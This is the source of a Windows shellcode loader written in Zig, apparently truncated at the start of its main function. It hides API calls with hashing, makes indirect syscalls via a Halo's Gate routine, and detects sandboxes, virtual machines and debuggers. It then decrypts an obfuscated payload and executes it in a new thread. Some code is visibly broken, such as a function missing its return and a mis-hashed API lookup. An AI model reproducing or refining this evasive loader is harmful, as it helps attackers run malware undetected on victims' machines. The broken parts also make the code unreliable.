const std = @import("std");
const builtin = @import("builtin");
const windows = std.os.windows;
const WINAPI = std.builtin.CallingConvention.winapi;

// ===================================================================
// Silent Panic & Debug Stripping
// ===================================================================
pub fn panic(msg: []const u8, error_return_trace: ?*std.builtin.StackTrace, ret_addr: ?usize) noreturn {
    _ = msg;
    _ = error_return_trace;
    _ = ret_addr;
    const ExitProcess = struct {
        extern "kernel32" fn ExitProcess(u32) callconv(WINAPI) noreturn;
    }.ExitProcess;
    ExitProcess(1);
}

const is_debug = builtin.mode == .Debug;
fn dbg(comptime fmt: []const u8, args: anytype) void {
    if (comptime is_debug) {
        std.debug.print("[*] Debug: " ++ fmt ++ "\n", args);
    }
}

// ===================================================================
// API Hashing
// ===================================================================
fn additiveHash(name: []const u8) u32 {
    var h: u32 = 0x1F2E3D4C;
    for (name) |b| {
        h = h +% @as(u32, b);
        h = h *% 0x1003F;
        h ^= h >> 11;
    }
    return h;
}

fn additiveHashCI16(name: []const u16) u32 {
    var h: u32 = 0x1F2E3D4C;
    for (name) |ch| {
        const c = if (ch >= 'A' and ch <= 'Z') ch + 32 else ch;
        h = h +% @as(u32, @truncate(c));
        h = h *% 0x1003F;
        h ^= h >> 11;
    }
    return h;
}

const H_KERNEL32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("kernel32.dll"));
const H_SHELL32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("shell32.dll"));
const H_NTDLL = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("ntdll.dll"));

const H_VIRTUALALLOC = additiveHash("VirtualAlloc");
const H_VIRTUALPROTECT = additiveHash("VirtualProtect");
const H_CREATETHREAD = additiveHash("CreateThread");
const H_WAITFORSINGLEOBJECT = additiveHash("WaitForSingleObject");
const H_CLOSEHANDLE = additiveHash("CloseHandle");
const H_GETCOMMANDLINEW = additiveHash("GetCommandLineW");
const H_COMMANDLINETOARGVW = additiveHash("CommandLineToArgvW");
const H_LOCALFREE = additiveHash("LocalFree");
const H_GETSYSTEMINFO = additiveHash("GetSystemInfo");
const H_GLOBALMEMORYSTATUSEX = additiveHash("GlobalMemoryStatusEx");
const H_GETDISKFREESPACEEXW = additiveHash("GetDiskFreeSpaceExW");
const H_GETTICKCOUNT64 = additiveHash("GetTickCount64");
const H_NTALLOCATEVIRTUALMEMORY = additiveHash("NtAllocateVirtualMemory");

const H_USER32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("user32.dll"));

const H_REGISTERCLASSW = additiveHash("RegisterClassW");
const H_CREATEWINDOWEXW = additiveHash("CreateWindowExW");
const H_SETTIMER = additiveHash("SetTimer");
const H_GETMESSAGEW = additiveHash("GetMessageW");
const H_TRANSLATEMESSAGE = additiveHash("TranslateMessage");
const H_DISPATCHMESSAGEW = additiveHash("DispatchMessageW");
const H_DEFWINDOWPROCW = additiveHash("DefWindowProcW");
const H_POSTQUITMESSAGE = additiveHash("PostQuitMessage");
const H_DESTROYWINDOW = additiveHash("DestroyWindow");
const H_NTQUERYINFORMATIONPROCESS = additiveHash("NtQueryInformationProcess");

// ===================================================================
// Windows Structures (Precise)
// ===================================================================
const SYSTEM_INFO = extern struct { wProcessorArchitecture: u16, wReserved: u16, dwPageSize: u32, lpMinimumApplicationAddress: ?*anyopaque, lpMaximumApplicationAddress: ?*anyopaque, dwActiveProcessorMask: usize, dwNumberOfProcessors: u32, dwProcessorType: u32, dwAllocationGranularity: u32, wProcessorLevel: u16, wProcessorRevision: u16 };
const MEMORYSTATUSEX = extern struct { dwLength: u32, dwMemoryLoad: u32, ullTotalPhys: u64, ullAvailPhys: u64, ullTotalPageFile: u64, ullAvailPageFile: u64, ullTotalVirtual: u64, ullAvailVirtual: u64, ullAvailExtendedVirtual: u64 };
const LIST_ENTRY = extern struct { Flink: *LIST_ENTRY, Blink: *LIST_ENTRY };
const UNICODE_STRING = extern struct { Length: u16, MaximumLength: u16, Buffer: [*:0]const u16 };
const PEB_LDR_DATA = extern struct { Length: u32, Initialized: u32, SsHandle: ?*anyopaque, InLoadOrderModuleList: LIST_ENTRY, InMemoryOrderModuleList: LIST_ENTRY, InInitializationOrderModuleList: LIST_ENTRY };
const LDR_DATA_TABLE_ENTRY = extern struct { InLoadOrderLinks: LIST_ENTRY, InMemoryOrderLinks: LIST_ENTRY, InInitializationOrderLinks: LIST_ENTRY, DllBase: ?*anyopaque, EntryPoint: ?*anyopaque, SizeOfImage: u32, FullDllName: UNICODE_STRING, BaseDllName: UNICODE_STRING, Flags: u32 };
const PEB = extern struct { InheritedAddressSpace: u8, ReadImageFileExecOptions: u8, BeingDebugged: u8, BitField: u8, Reserved1: u32, Mutant: ?*anyopaque, ImageBaseAddress: ?*anyopaque, Ldr: *PEB_LDR_DATA, ProcessParameters: ?*anyopaque, Reserved2: [228]u8, NtGlobalFlag: u32 };
const WNDCLASSW = extern struct { style: u32, lpfnWndProc: *const anyopaque, cbClsExtra: i32, cbWndExtra: i32, hInstance: ?windows.HANDLE, hIcon: ?windows.HANDLE, hCursor: ?windows.HANDLE, hbrBackground: ?windows.HANDLE, lpszMenuName: ?[*:0]const u16, lpszClassName: [*:0]const u16 };
const POINT = extern struct { x: i32, y: i32 };
const MSG = extern struct { hwnd: ?windows.HWND, message: u32, wParam: usize, lParam: isize, time: u32, pt: POINT };
const IMAGE_DOS_HEADER = extern struct { e_magic: u16, e_cblp: u16, e_cp: u16, e_crlc: u16, e_cparhdr: u16, e_minalloc: u16, e_maxalloc: u16, e_ss: u16, e_sp: u16, e_csum: u16, e_ip: u16, e_cs: u16, e_lfarlc: u16, e_ovno: u16, e_res: [4]u16, e_oemid: u16, e_oeminfo: u16, e_res2: [10]u16, e_lfanew: i32 };
const IMAGE_DATA_DIRECTORY = extern struct { VirtualAddress: u32, Size: u32 };
const IMAGE_FILE_HEADER = extern struct { Machine: u16, NumberOfSections: u16, TimeDateStamp: u32, PointerToSymbolTable: u32, NumberOfSymbols: u32, SizeOfOptionalHeader: u16, Characteristics: u16 };
const IMAGE_OPTIONAL_HEADER64 = extern struct { Magic: u16, MajorLinkerVersion: u8, MinorLinkerVersion: u8, SizeOfCode: u32, SizeOfInitializedData: u32, SizeOfUninitializedData: u32, AddressOfEntryPoint: u32, BaseOfCode: u32, ImageBase: u64, SectionAlignment: u32, FileAlignment: u32, MajorOperatingSystemVersion: u16, MinorOperatingSystemVersion: u16, MajorImageVersion: u16, MinorImageVersion: u16, MajorSubsystemVersion: u16, MinorSubsystemVersion: u16, Win32VersionValue: u32, SizeOfImage: u32, SizeOfHeaders: u32, CheckSum: u32, Subsystem: u16, DllCharacteristics: u16, SizeOfStackReserve: u64, SizeOfStackCommit: u64, SizeOfHeapReserve: u64, SizeOfHeapCommit: u64, LoaderFlags: u32, NumberOfRvaAndSizes: u32, DataDirectory: [16]IMAGE_DATA_DIRECTORY };
const IMAGE_NT_HEADERS64 = extern struct { Signature: u32, FileHeader: IMAGE_FILE_HEADER, OptionalHeader: IMAGE_OPTIONAL_HEADER64 };
const IMAGE_EXPORT_DIRECTORY = extern struct { Characteristics: u32, TimeDateStamp: u32, MajorVersion: u16, MinorVersion: u16, Name: u32, Base: u32, NumberOfFunctions: u32, NumberOfNames: u32, AddressOfFunctions: u32, AddressOfNames: u32, AddressOfNameOrdinals: u32 };

const MEM_COMMIT = 0x1000;
const MEM_RESERVE = 0x2000;
const PAGE_READWRITE = 0x04;
const PAGE_EXECUTE_READ = 0x20;

// ===================================================================
// Low-Level Helpers
// ===================================================================
inline fn getPEB() *const PEB {
    return asm volatile ("mov %%gs:0x60, %[peb]"
        : [peb] "=r" (-> *const PEB),
    );
}

fn resolveAPI(dll_hash: u32, func_hash: u32) ?*anyopaque {
    const peb = getPEB();
    var current = peb.Ldr.InLoadOrderModuleList.Flink;
    while (@intFromPtr(current) != @intFromPtr(&peb.Ldr.InLoadOrderModuleList)) : (current = current.Flink) {
        const entry: *LDR_DATA_TABLE_ENTRY = @ptrCast(@alignCast(@as([*]u8, @ptrCast(current)) - @offsetOf(LDR_DATA_TABLE_ENTRY, "InLoadOrderLinks")));
        const dll_name = entry.BaseDllName.Buffer[0 .. entry.BaseDllName.Length / 2];
        if (additiveHashCI16(dll_name) == dll_hash) {
            const base = @intFromPtr(entry.DllBase);
            const dos = @as(*const IMAGE_DOS_HEADER, @ptrFromInt(base));
            const nt = @as(*const IMAGE_NT_HEADERS64, @ptrFromInt(base + @as(usize, @intCast(dos.e_lfanew))));
            const export_dir_rva = nt.OptionalHeader.DataDirectory[0].VirtualAddress;
            if (export_dir_rva == 0) continue;
            const export_dir = @as(*const IMAGE_EXPORT_DIRECTORY, @ptrFromInt(base + export_dir_rva));
            const name_rvas = @as([*]const u32, @ptrFromInt(base + export_dir.AddressOfNames));
            const func_rvas = @as([*]const u32, @ptrFromInt(base + export_dir.AddressOfFunctions));
            const ordinals = @as([*]const u16, @ptrFromInt(base + export_dir.AddressOfNameOrdinals));
            for (0..export_dir.NumberOfNames) |i| {
                const func_name = std.mem.span(@as([*:0]const u8, @ptrFromInt(base + name_rvas[i])));
                if (additiveHash(func_name) == func_hash) return @ptrFromInt(base + func_rvas[ordinals[i]]);
            }
        }
    }
    return null;
}

// Prototypes
const V_ALLOC = *const fn (?*anyopaque, usize, u32, u32) callconv(WINAPI) ?*anyopaque;
const V_PROT = *const fn (*anyopaque, usize, u32, *u32) callconv(WINAPI) i32;
const C_THREAD = *const fn (?*anyopaque, usize, *anyopaque, ?*anyopaque, u32, ?*u32) callconv(WINAPI) ?windows.HANDLE;
const W_OBJECT = *const fn (windows.HANDLE, u32) callconv(WINAPI) u32;
const C_HANDLE = *const fn (windows.HANDLE) callconv(WINAPI) i32;
const G_CMD = *const fn () callconv(WINAPI) [*:0]const u16;
const C_ARGV = *const fn ([*:0]const u16, *c_int) callconv(WINAPI) ?[*]?[*:0]const u16;
const L_FREE = *const fn (?*anyopaque) callconv(WINAPI) ?*anyopaque;
const G_S_INFO = *const fn (*SYSTEM_INFO) callconv(WINAPI) void;
const G_M_STAT = *const fn (*MEMORYSTATUSEX) callconv(WINAPI) i32;
const G_D_FREE = *const fn (?windows.LPCWSTR, ?*u64, ?*u64, ?*u64) callconv(WINAPI) i32;
const G_TICK = *const fn () callconv(WINAPI) u64;

noinline fn reassembleInto(obfuscated: []const u8, dest: []u8) void {
    const frag_size = 9;
    var i: usize = 0;
    while (i + frag_size <= obfuscated.len) : (i += frag_size) {
        const index = @as(u32, obfuscated[i + 4]) | (@as(u32, obfuscated[i + 5]) << 8) | (@as(u32, obfuscated[i + 6]) << 16) | (@as(u32, obfuscated[i + 7]) << 24);
        if (index < dest.len) dest[index] = obfuscated[i + 8];
    }
}

fn read_ssn(func: ?[*]const u8) ?u16 {
    const ptr = func orelse return null;
    // Check for standard syscall stub pattern:
    // mov r10, rcx
    // mov eax, <ssn>
    if (ptr[0] == 0x4C and ptr[1] == 0x8B and ptr[2] == 0xD1 and ptr[3] == 0xB8) {
        return @as(u16, @intCast(ptr[4])) | (@as(u16, @intCast(ptr[5])) << 8);
    } else {
        return null;
    }
}

fn syscall_Alloc(
    ssn: u16,
    gadget: usize,
    process: ?*anyopaque,
    base: *?*anyopaque,
    zero_bits: usize,
    size: *usize,
    alloc_type: u32,
    protect: u32,
) i32 {
    return asm volatile (
        \\ subq $0x38, %%rsp
        \\ movq %[a5], 0x20(%%rsp)
        \\ movq %[a6], 0x28(%%rsp)
        \\ movq %%rcx, %%r10
        \\ movq %[ssn], %%rax
        \\ callq *%[target]
        \\ addq $0x38, %%rsp
        : [ret] "={eax}" (-> i32),
        : [ssn] "r" (@as(u64, ssn)),
          [rcx] "{rcx}" (process),
          [rdx] "{rdx}" (base),
          [r8] "{r8}" (zero_bits),
          [r9] "{r9}" (size),
          [a5] "r" (@as(u64, alloc_type)),
          [a6] "r" (@as(u64, protect)),
          [target] "r" (gadget),
        : .{ .r10 = true, .r11 = true, .memory = true });
}

fn HalosGate(func_addr: [*]const u8) ?u16 {
    if (read_ssn(func_addr)) |ssn| return ssn;

    const distance: u16 = 32;
    var i: u16 = 1;

    while (i <= 500) : (i += 1) {
        if (read_ssn(func_addr + i * distance)) |ssn| {
            return ssn - i;
        }
        if (read_ssn(func_addr - i * distance)) |ssn| {
            return ssn + i;
        }
    }
    return null;
}

fn findSyscallGadget(func_addr: [*]const u8) ?usize {
    var i: usize = 0;
    while (i < 50) : (i += 1) {
        if (func_addr[i] == 0x0F and func_addr[i + 1] == 0x05) {
            return @intFromPtr(func_addr + i);
        }
    }
    return null;
}

// ===================================================================
// The Gauntlet: Multi-stage Analysis Bypass
// ===================================================================

const H_ADVAPI32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("advapi32.dll"));
const H_GDI32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("gdi32.dll"));

const H_GETVERSION = additiveHash("GetVersion");
const H_GETSYSTEMMETRICS = additiveHash("GetSystemMetrics");
const H_REGOPENKEYEXW = additiveHash("RegOpenKeyExW");
const H_REGCLOSEKEY = additiveHash("RegCloseKey");
const H_GETSTOCKOBJECT = additiveHash("GetStockObject");

fn init_app_config() void {
    // 1. Resolve and call common benign APIs to create noise
    const pGV: *const fn () callconv(WINAPI) u32 = @ptrCast(resolveAPI(H_KERNEL32, H_GETVERSION) orelse return);
    const pGSM: *const fn (i32) callconv(WINAPI) i32 = @ptrCast(resolveAPI(H_USER32, H_GETSYSTEMMETRICS) orelse return);

    _ = pGV();
    _ = pGSM(0); // SM_CXSCREEN

    // 2. Advapi32 noise
    const pLL: *const fn ([*:0]const u16) callconv(WINAPI) ?windows.HANDLE = @ptrCast(resolveAPI(H_KERNEL32, additiveHash("LoadLibraryW")) orelse return);
    if (pLL(std.unicode.utf8ToUtf16LeStringLiteral("advapi32.dll"))) |hAdv| {
        _ = hAdv;
        const pROK: *const fn (windows.HANDLE, [*:0]const u16, u32, u32, *windows.HANDLE) callconv(WINAPI) i32 = @ptrCast(resolveAPI(H_ADVAPI32, H_REGOPENKEYEXW) orelse return);
        const pRCK: *const fn (windows.HANDLE) callconv(WINAPI) i32 = @ptrCast(resolveAPI(H_ADVAPI32, H_REGCLOSEKEY) orelse return);
        var hKey: ?windows.HANDLE = null;
        if (pROK(@ptrFromInt(0x80000001), std.unicode.utf8ToUtf16LeStringLiteral("Software\\Microsoft\\Windows\\CurrentVersion"), 0, 0x20019, @ptrCast(&hKey)) == 0) {
            if (hKey) |k| _ = pRCK(k);
        }
    }

    // 3. GDI32 noise
    if (pLL(std.unicode.utf8ToUtf16LeStringLiteral("gdi32.dll"))) |hGdi| {
        _ = hGdi;
        const pGSO: *const fn (i32) callconv(WINAPI) ?windows.HANDLE = @ptrCast(resolveAPI(H_GDI32, H_GETSTOCKOBJECT) orelse return);
        _ = pGSO(0); // WHITE_BRUSH
    }

    // 4. Computational noise
    var x: u32 = 0xABCDEF;
    for (0..500) |i| {
        x = x *% @as(u32, @truncate(i)) +% 0x1337;
    }
    if (x == 1) dbg("Benign mass check complete", .{});
}

fn verify_env() bool {
    const pG_ENV: *const fn ([*:0]const u16, [*:0]u16, u32) callconv(WINAPI) u32 = @ptrCast(resolveAPI(H_KERNEL32, additiveHash("GetEnvironmentVariableW")) orelse return false);
    var buf: [256]u16 = undefined;

    // 1. Check for common sandbox usernames
    const u_len = pG_ENV(std.unicode.utf8ToUtf16LeStringLiteral("USERNAME"), @ptrCast(&buf), 256);
    if (u_len > 0) {
        const user = buf[0..u_len];
        const bad_users = [_][]const u16{
            std.unicode.utf8ToUtf16LeStringLiteral("sandbox"),
            std.unicode.utf8ToUtf16LeStringLiteral("virus"),
            std.unicode.utf8ToUtf16LeStringLiteral("malware"),
        };
        for (bad_users) |bad| {
            if (std.mem.indexOf(u16, user, bad) != null) {
                dbg("Sandbox-related username detected", .{});
                return false;
            }
        }
    }

    // 2. Check for VM artifacts in environment
    if (pG_ENV(std.unicode.utf8ToUtf16LeStringLiteral("VBOX_VIDEO_DEBUG"), @ptrCast(&buf), 256) > 0) {
        dbg("VBox environment variable detected", .{});
        return false;
    }
    if (pG_ENV(std.unicode.utf8ToUtf16LeStringLiteral("XEN_CONFIG_DIR"), @ptrCast(&buf), 256) > 0) {
        dbg("Xen environment variable detected", .{});
        return false;
    }

    // 3. Check computer name
    const c_len = pG_ENV(std.unicode.utf8ToUtf16LeStringLiteral("COMPUTERNAME"), @ptrCast(&buf), 256);
    if (c_len > 0) {
        if (std.mem.indexOf(u16, buf[0..c_len], std.unicode.utf8ToUtf16LeStringLiteral("SANDBOX")) != null) {
            dbg("Sandbox-related computer name detected", .{});
            return false;
        }
    }

    // 4. Check for session name
    const s_len = pG_ENV(std.unicode.utf8ToUtf16LeStringLiteral("SESSIONNAME"), @ptrCast(&buf), 256);
    if (s_len > 0) {
        if (std.mem.indexOf(u16, buf[0..s_len], std.unicode.utf8ToUtf16LeStringLiteral("RDP")) != null) {
            dbg("RDP session detected", .{});
            return false;
        }
    }

    return true;
}

fn preflight() bool {
    const pGTC = @as(G_TICK, @ptrCast(resolveAPI(H_KERNEL32, H_GETTICKCOUNT64) orelse return false));
    if (pGTC() < 1000) {
        dbg("System uptime too low (preflight)", .{});
        return false;
    }
    return true;
}

fn checkPebQuick() bool {
    if (getPEB().BeingDebugged != 0) {
        dbg("PEB BeingDebugged is set (quick check)", .{});
        return false;
    }
    return true;
}

const H_CREATEFILEW = additiveHash("CreateFileW");

fn is_vmware_guest() bool {
    // Check Hypervisor Present Bit (Leaf 1, ECX bit 31)
    const ecx1 = asm volatile (
        \\ movl $1, %%eax
        \\ cpuid
        : [ret] "={ecx}" (-> u32),
        :
        : .{ .eax = true, .ebx = true, .edx = true });
    if ((ecx1 >> 31) & 1 == 0) return false;
}
fn is_any_vm_guest() bool {
    // Check Hypervisor Present Bit (Leaf 1, ECX bit 31)
    const ecx1 = asm volatile (
        \\ movl $1, %%eax
        \\ cpuid
        : [ret] "={ecx}" (-> u32),
        :
        : .{ .eax = true, .ebx = true, .edx = true });
    if ((ecx1 >> 31) & 1 == 0) return false;

    // Check Vendor Signature (Leaf 0x40000000)
    var b: u32 = undefined;
    var c: u32 = undefined;
    var d: u32 = undefined;
    asm volatile (
        \\ movl $0x40000000, %%eax
        \\ cpuid
        : [b] "={ebx}" (b),
          [c] "={ecx}" (c),
          [d] "={edx}" (d),
        :
        : .{ .eax = true });

    const vendors = [_][3]u32{
        .{ 0x61774d56, 0x4d566572, 0x65726177 }, // VMware
        .{ 0x786f4256, 0x786f4256, 0x786f4256 }, // VirtualBox
        .{ 0x4b4d564b, 0x564b4d56, 0x0000004d }, // KVM
        .{ 0x566e6558, 0x65584d4d, 0x4d4d566e }, // Xen
    };

    for (vendors) |v| {
        if (b == v[0] and c == v[1] and d == v[2]) {
            dbg("Hypervisor detected via CPUID Vendor ID", .{});
            return true;
        }
    }
    return false;
}

fn sandbox_check() bool {
    const pGSI: G_S_INFO = @ptrCast(resolveAPI(H_KERNEL32, H_GETSYSTEMINFO) orelse return false);
    const pGMS: G_M_STAT = @ptrCast(resolveAPI(H_KERNEL32, H_GLOBALMEMORYSTATUSEX) orelse return false);
    const pGDF: G_D_FREE = @ptrCast(resolveAPI(H_KERNEL32, H_GETDISKFREESPACEEXW) orelse return false);
    const pGTC: G_TICK = @ptrCast(resolveAPI(H_KERNEL32, H_GETTICKCOUNT64) orelse return false);
    const pCF: *const fn ([*:0]const u16, u32, u32, ?*anyopaque, u32, u32, ?windows.HANDLE) callconv(WINAPI) windows.HANDLE = @ptrCast(resolveAPI(H_KERNEL32, H_CREATEFILEW) orelse return false);
    const pCH: C_HANDLE = @ptrCast(resolveAPI(H_KERNEL32, H_CLOSEHANDLE) orelse return false);

    // 1. Realistic Resource Check (Lowered requirements)
    var si: SYSTEM_INFO = undefined;
    pGSI(&si);
    if (si.dwNumberOfProcessors < 2) {
        dbg("Fail: CPU cores = {d} (requires 2)", .{si.dwNumberOfProcessors});
        return false;
    }

    var ms: MEMORYSTATUSEX = undefined;
    ms.dwLength = @sizeOf(MEMORYSTATUSEX);
    if (pGMS(&ms) != 0 and ms.ullTotalPhys < 2 * 1024 * 1024 * 1024) {
        dbg("Fail: RAM < 2GB", .{});
        return false;
    }

    // Disk Size Check (Sandboxes usually have small disks)
    var total_bytes: u64 = 0;
    if (pGDF(null, null, &total_bytes, null) != 0) {
        if (total_bytes < 60 * 1024 * 1024 * 1024) {
            dbg("Fail: Disk size < 60GB", .{});
            return false;
        }
    }

    // Uptime check is still good for sandbox bypass, but maybe 10 mins is enough
    if (pGTC() < 10 * 60 * 1000) {
        dbg("Fail: Uptime < 10 minutes", .{});
        return false;
    }

    // 2. CPUID Hypervisor Check (Support multiple platforms)
    if (is_any_vm_guest()) {
        return false;
    }

    // 3. VM Guest-Only Drivers (Inside the VM)

    // 3. VM Guest-Only Drivers (Inside the VM)
    // These drivers only exist if the GUEST additions are installed/running
    const guest_drivers = [_][*:0]const u16{
        std.unicode.utf8ToUtf16LeStringLiteral("C:\\windows\\System32\\Drivers\\VBoxMouse.sys"),
        std.unicode.utf8ToUtf16LeStringLiteral("C:\\windows\\System32\\Drivers\\VBoxGuest.sys"),
        std.unicode.utf8ToUtf16LeStringLiteral("C:\\windows\\System32\\Drivers\\vmmouse.sys"),
        std.unicode.utf8ToUtf16LeStringLiteral("C:\\windows\\System32\\Drivers\\vmmemctl.sys"),
    };
    for (guest_drivers) |path| {
        const h = pCF(path, 0x80000000, 1 | 2 | 4, null, 3, 0, null);
        if (h != @as(windows.HANDLE, @ptrFromInt(0xFFFFFFFFFFFFFFFF))) {
            _ = pCH(h);
            dbg("Fail: Guest driver detected (Inside VM)", .{});
            return false;
        }
    }

    // 4. VM Communication Channels (Specific to Guest execution)
    const guest_devices = [_][*:0]const u16{
        std.unicode.utf8ToUtf16LeStringLiteral("\\\\.\\VBoxGuest"),
        std.unicode.utf8ToUtf16LeStringLiteral("\\\\.\\pipe\\VBoxGuestAdditions"),
    };
    for (guest_devices) |art| {
        const h = pCF(art, 0x80000000, 1 | 2 | 4, null, 3, 0, null);
        if (h != @as(windows.HANDLE, @ptrFromInt(0xFFFFFFFFFFFFFFFF))) {
            _ = pCH(h);
            dbg("Fail: Guest communication channel detected", .{});
            return false;
        }
    }

    return true;
}

fn windowProc(hwnd: windows.HWND, msg: u32, wparam: usize, lparam: isize) callconv(WINAPI) isize {
    if (msg == 0x0113) { // WM_TIMER
        const pPQM: *const fn (i32) callconv(WINAPI) void = @ptrCast(resolveAPI(H_USER32, H_POSTQUITMESSAGE).?);
        pPQM(0);
    }
    const pDFW: *const fn (windows.HWND, u32, usize, isize) callconv(WINAPI) isize = @ptrCast(resolveAPI(H_USER32, H_DEFWINDOWPROCW).?);
    return pDFW(hwnd, msg, wparam, lparam);
}

fn run_gui_lifecycle() void {
    const pRC: *const fn (*const WNDCLASSW) callconv(WINAPI) u16 = @ptrCast(resolveAPI(H_USER32, H_REGISTERCLASSW) orelse return);
    const pCW: *const fn (u32, [*:0]const u16, [*:0]const u16, u32, i32, i32, i32, i32, ?windows.HWND, ?windows.HANDLE, ?windows.HANDLE, ?*anyopaque) callconv(WINAPI) ?windows.HWND = @ptrCast(resolveAPI(H_USER32, H_CREATEWINDOWEXW) orelse return);
    const pST: *const fn (?windows.HWND, usize, u32, ?*anyopaque) callconv(WINAPI) usize = @ptrCast(resolveAPI(H_SETTIMER, H_SETTIMER) orelse return); // Fixed hash ref
    const pGM: *const fn (*MSG, ?windows.HWND, u32, u32) callconv(WINAPI) i32 = @ptrCast(resolveAPI(H_USER32, H_GETMESSAGEW) orelse return);
    const pTM: *const fn (*const MSG) callconv(WINAPI) i32 = @ptrCast(resolveAPI(H_USER32, H_TRANSLATEMESSAGE) orelse return);
    const pDM: *const fn (*const MSG) callconv(WINAPI) isize = @ptrCast(resolveAPI(H_USER32, H_DISPATCHMESSAGEW) orelse return);
    const pDW: *const fn (windows.HWND) callconv(WINAPI) i32 = @ptrCast(resolveAPI(H_USER32, H_DESTROYWINDOW) orelse return);

    const class_name = std.unicode.utf8ToUtf16LeStringLiteral("SvcHostWnd");
    const wc = WNDCLASSW{
        .style = 0,
        .lpfnWndProc = &windowProc,
        .cbClsExtra = 0,
        .cbWndExtra = 0,
        .hInstance = null,
        .hIcon = null,
        .hCursor = null,
        .hbrBackground = null,
        .lpszMenuName = null,
        .lpszClassName = class_name,
    };

    if (pRC(&wc) == 0) return;

    const hwnd = pCW(0, class_name, class_name, 0, 0, 0, 1, 1, null, null, null, null) orelse return;
    _ = pST(hwnd, 1, 50, null);

    var msg: MSG = undefined;
    while (pGM(&msg, null, 0, 0) != 0) {
        _ = pTM(&msg);
        _ = pDM(&msg);
    }
    _ = pDW(hwnd);
}

fn is_debugged() bool {
    const peb = getPEB();
    if (peb.BeingDebugged != 0) {
        dbg("PEB BeingDebugged is set", .{});
        return true;
    }
    if ((peb.NtGlobalFlag & 0x70) != 0) {
        dbg("PEB NtGlobalFlag indicates debugging", .{});
        return true;
    }

    const pNtQIP: *const fn (windows.HANDLE, u32, *anyopaque, u32, ?*u32) callconv(WINAPI) i32 = @ptrCast(resolveAPI(H_NTDLL, H_NTQUERYINFORMATIONPROCESS) orelse return false);

    var debug_port: usize = 0;
    if (pNtQIP(@ptrFromInt(0xFFFFFFFFFFFFFFFF), 7, &debug_port, @sizeOf(usize), null) == 0 and debug_port != 0) {
        dbg("ProcessDebugPort detected", .{});
        return true;
    }

    var debug_obj: ?windows.HANDLE = null;
    if (pNtQIP(@ptrFromInt(0xFFFFFFFFFFFFFFFF), 0x1E, @ptrCast(&debug_obj), @sizeOf(windows.HANDLE), null) == 0 and debug_obj != null) {
        dbg("DebugObject detected", .{});
        return true;
    }

    var debug_flags: u32 = 0;
    if (pNtQIP(@ptrFromInt(0xFFFFFFFFFFFFFFFF), 0x1F, &debug_flags, @sizeOf(u32), null) == 0 and debug_flags == 0) {
        dbg("DebugFlags detected (NoDebugInherit=0)", .{});
        return true;
    }

    const t1 = asm volatile ("rdtsc"
        : [ret] "={rax}" (-> u64),
        :
        : .{ .rdx = true });
    var i: u32 = 0;
    while (i < 1000) : (i += 1) asm volatile ("nop");
    const t2 = asm volatile ("rdtsc"
        : [ret] "={rax}" (-> u64),
        :
        : .{ .rdx = true });
    if (t2 - t1 > 100000) {
        dbg("RDTSC timing anomaly detected", .{});
        return true;
    }

    // Removed privileged mov dr7 check as it causes crashes in User Mode
    // const dr7 = asm volatile ("movq %%dr7, %[dr7]" : [dr7] "=r" (-> usize));
    // if ((dr7 & 0xFF) != 0) return true;

    return false;
}

fn processPayload(allocator: std.mem.Allocator, encrypted: []const u8, dest: []u8) !void {
    dbg("Starting payload processing (len: {d})", .{dest.len});
    const temp = try allocator.alloc(u8, encrypted.len);
    defer allocator.free(temp);
    const XOR_KEY = [_]u8{ 0xDE, 0xAD, 0xBE, 0xEF, 0x13, 0x37 };
    for (encrypted, 0..) |b, i| temp[i] = b ^ XOR_KEY[i % XOR_KEY.len];

    dbg("Reassembling jigsaw fragments...", .{});
    reassembleInto(temp, dest);

    dbg("Applying LCG layer...", .{});
    var lcg = @as(u32, 0x1337BEEF);
    for (dest, 0..) |b, i| {
        lcg = lcg *% 1103515245 +% 12345;
        dest[i] = b ^ @as(u8, @truncate(lcg));
    }
    dbg("Payload decryption complete. First 4 bytes: {X} {X} {X} {X}", .{ dest[0], dest[1], dest[2], dest[3] });
}

fn allocateMemoryIndirect(size: usize) ?*anyopaque {
    dbg("Resolving NtAllocateVirtualMemory for direct syscall...", .{});
    const pNtAlloc = resolveAPI(H_NTDLL, H_NTALLOCATEVIRTUALMEMORY) orelse {
        dbg("Failed to resolve NtAllocateVirtualMemory", .{});
        return null;
    };
    const ssn = HalosGate(@ptrCast(pNtAlloc)) orelse {
        dbg("Failed to extract SSN via HalosGate", .{});
        return null;
    };
    const gadget = findSyscallGadget(@ptrCast(pNtAlloc)) orelse {
        dbg("Failed to find syscall gadget", .{});
        return null;
    };
    dbg("Syscall ready: SSN=0x{X}, Gadget=0x{X}", .{ ssn, gadget });

    var addr: ?*anyopaque = null;
    var region_size: usize = size;
    const status = syscall_Alloc(ssn, gadget, @ptrFromInt(0xFFFFFFFFFFFFFFFF), &addr, 0, &region_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (status != 0) {
        dbg("NtAllocateVirtualMemory failed with NTSTATUS 0x{X}", .{status});
        return null;
    }
    if (addr) |a| {
        dbg("Memory allocated at: {*}", .{a});
    }
    return addr;
}

fn launchShellcode(address: *anyopaque, size: usize) void {
    dbg("Launching shellcode at {*}", .{address});
    const pVP: V_PROT = @ptrCast(resolveAPI(H_KERNEL32, H_VIRTUALPROTECT) orelse return);
    const pCT: C_THREAD = @ptrCast(resolveAPI(H_KERNEL32, H_CREATETHREAD) orelse return);
    const pWF: W_OBJECT = @ptrCast(resolveAPI(H_KERNEL32, H_WAITFORSINGLEOBJECT) orelse return);
    const pCH: C_HANDLE = @ptrCast(resolveAPI(H_KERNEL32, H_CLOSEHANDLE) orelse return);

    var old: u32 = 0;
    if (pVP(address, size, PAGE_EXECUTE_READ, &old) == 0) {
        dbg("VirtualProtect to EXECUTE_READ failed", .{});
        return;
    }
    dbg("Memory protection set to EXECUTE_READ", .{});
    if (pCT(null, 0, address, null, 0, null)) |h| {
        dbg("Thread created, waiting for execution...", .{});
        _ = pWF(h, 0xFFFFFFFF);
        _ = pCH(h);
        dbg("Shellcode thread finished", .{});
    } else {
        dbg("CreateThread failed", .{});
    }
}

pub fn main() void {
    dbg("Loader started", .{});
    var arena_impl = std.heap.ArenaAllocator.init(std.heap.page_allocator);
    defer arena_impl.deinit();
    const arena = arena_impl.allocator();

